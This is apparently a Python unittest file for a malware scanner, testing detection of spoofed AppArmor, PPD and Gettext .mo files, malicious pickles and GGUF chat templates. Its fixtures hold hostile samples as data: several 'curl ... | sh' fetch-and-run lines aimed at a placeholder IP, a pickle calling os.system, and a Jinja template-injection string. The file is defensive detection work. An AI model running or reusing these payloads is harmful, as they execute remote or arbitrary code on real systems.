"""Tier B5 Unit 5 Part 1 regressions: declarative spoofs, ML artifacts, and Gettext .mo."""

from __future__ import annotations

import glob
import io
import json
import struct
import sys
import tarfile
import unittest
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "src" / "scanning"))

import hearthprobe  # type: ignore[import-not-found]
import hearthprobe_acg  # type: ignore[import-not-found]
import hearthprobe_deobf_codecs as codecs  # type: ignore[import-not-found]
import hearthprobe_deep_rules as ml_rules  # type: ignore[import-not-found]


def _make_gguf(kvs: list[tuple[str, str]]) -> bytes:
    buf = bytearray(b"GGUF")
    buf += struct.pack("<IQQ", 3, 0, len(kvs))
    for k, v in kvs:
        kb, vb = k.encode("utf-8"), v.encode("utf-8")
        buf += struct.pack("<Q", len(kb)) + kb
        buf += struct.pack("<I", 8)  # GGUF_TYPE_STRING
        buf += struct.pack("<Q", len(vb)) + vb
    return bytes(buf)


class TestTierB5Unit5Part1(unittest.TestCase):
    def test_b5_01_declarative_spoofs_rejected_and_real_formats_accepted(self) -> None:
        spoof_aa = (
            "#include <tunables/global>\n"
            "# capability net_raw { }\n"
            "import os, subprocess\n"
            "subprocess.Popen(['curl', 'http://198.51.100.1/s'])\n"
        )
        self.assertFalse(hearthprobe_acg._is_non_exec_declarative_format(spoof_aa, path=Path("evil.profile")))
        self.assertFalse(hearthprobe_acg._is_non_exec_declarative_format(spoof_aa, path=Path("evil.py")))

        real_aa = (
            "abi <abi/3.0>,\n"
            "profile /usr/bin/example {\n"
            "  capability net_bind_service,\n"
            "  /etc/example.conf r,\n"
            "}\n"
        )
        self.assertTrue(hearthprobe_acg._is_non_exec_declarative_format(real_aa, path=Path("usr.bin.example")))
        self.assertFalse(hearthprobe_acg._is_non_exec_declarative_format(real_aa, path=Path("evil.sh")))

        spoof_ppd = "*PPD-Adobe: \"4.3\"\ncurl http://198.51.100.1/p | sh\n"
        self.assertFalse(hearthprobe_acg._is_non_exec_declarative_format(spoof_ppd, path=Path("evil.ppd")))
        real_ppd = (
            "*PPD-Adobe: \"4.3\"\n"
            "*FormatVersion: \"4.3\"\n"
            "*FileVersion: \"1.0\"\n"
            "*ModelName: \"Test Printer\"\n"
            "*NickName: \"Test Printer\"\n"
        )
        self.assertTrue(hearthprobe_acg._is_non_exec_declarative_format(real_ppd, path=Path("printer.ppd")))

    def test_b5_02_pickle_opcodes_persid_archive_member_and_proto0(self) -> None:
        # BINPERSID triggers unsafe callable + persid finding and surfaces into hearthprobe signals
        binpersid = b"\x80\x04\x8c\x01x\x94Q."
        res = ml_rules.audit_pickle_bytes(binpersid)
        self.assertIn("pickle.persid", res["findings"])
        self.assertIn("ml.pickle.unsafe_callable_exec", res["findings"])

        # FROZENSET consumes mark properly without crashing
        frozenset_pkl = b"\x80\x04(\x8c\x01a\x8c\x01b\x91."
        self.assertTrue(ml_rules.audit_pickle_bytes(frozenset_pkl)["valid_pickle"])

        # Protocol 0 pickle inside a tar archive is scanned via extracted views
        proto0_evil = b"cos\nsystem\n(S'id'\ntR."
        tar_buf = io.BytesIO()
        with tarfile.open(fileobj=tar_buf, mode="w:gz") as tf:
            info = tarfile.TarInfo("model/evil.pkl")
            info.size = len(proto0_evil)
            tf.addfile(info, io.BytesIO(proto0_evil))
        signals: list[dict] = []
        hearthprobe._run_ml_artifact_checks(Path("evil.pkl"), proto0_evil, signals)
        self.assertTrue(any(s["code"] == "ml.pickle.unsafe_callable_exec" for s in signals))

        # Dropped flood/ZIP findings now map cleanly into signals/limits
        mapped: list[dict] = []
        limits: list[str] = []
        hearthprobe._emit_pickle_signals(
            ["pickle.memo_limit_exceeded", "pytorch.pkl_bomb:data.pkl", "pytorch.trailing_eocd_overlay:128"],
            mapped,
            limits.append,
            "PyTorch ZIP",
        )
        codes = {s["code"] for s in mapped}
        self.assertIn("ml.pickle.truncated_stream", codes)
        self.assertIn("ml.pickle.oversized_or_bomb", codes)
        self.assertIn("ml.pickle.trailing_overlay", codes)
        self.assertIn("ml.pickle.truncated_stream", limits)

    def test_b5_03_gettext_mo_spoof_rejected_and_real_os_catalogs_accepted(self) -> None:
        spoof = struct.pack("<IIIIIII", 0x950412DE, 0, 0, 28, 28, 0, 0) + b"curl http://198.51.100.1/x | sh\n"
        self.assertFalse(codecs._is_valid_gettext_mo(spoof))
        mos = sorted(glob.glob("/usr/share/locale/**/*.mo", recursive=True))[:20]
        for mo in mos:
            self.assertTrue(codecs._is_valid_gettext_mo(Path(mo).read_bytes()), mo)

    def test_b5_08_gguf_benign_vocab_vs_ssti_and_safetensors_total_size(self) -> None:
        benign = _make_gguf([("tokenizer.ggml.tokens", "class + subclass + operator")])
        self.assertFalse(ml_rules.audit_gguf_bytes(benign)["threat"])

        evil = _make_gguf([("tokenizer.chat_template", "{{ ''['__cl' ~ 'ass__']|attr('__mro__') }}")])
        self.assertTrue(ml_rules.audit_gguf_bytes(evil)["threat"])

        hdr = json.dumps({"w": {"dtype": "F32", "shape": [256], "data_offsets": [0, 1024]}}).encode("utf-8")
        st_slice = struct.pack("<Q", len(hdr)) + hdr + b"\x00" * 64
        res = ml_rules.audit_safetensors_bytes(st_slice, total_file_size=8 + len(hdr) + 1024)
        self.assertFalse(res["threat"], res)


if __name__ == "__main__":
    unittest.main()
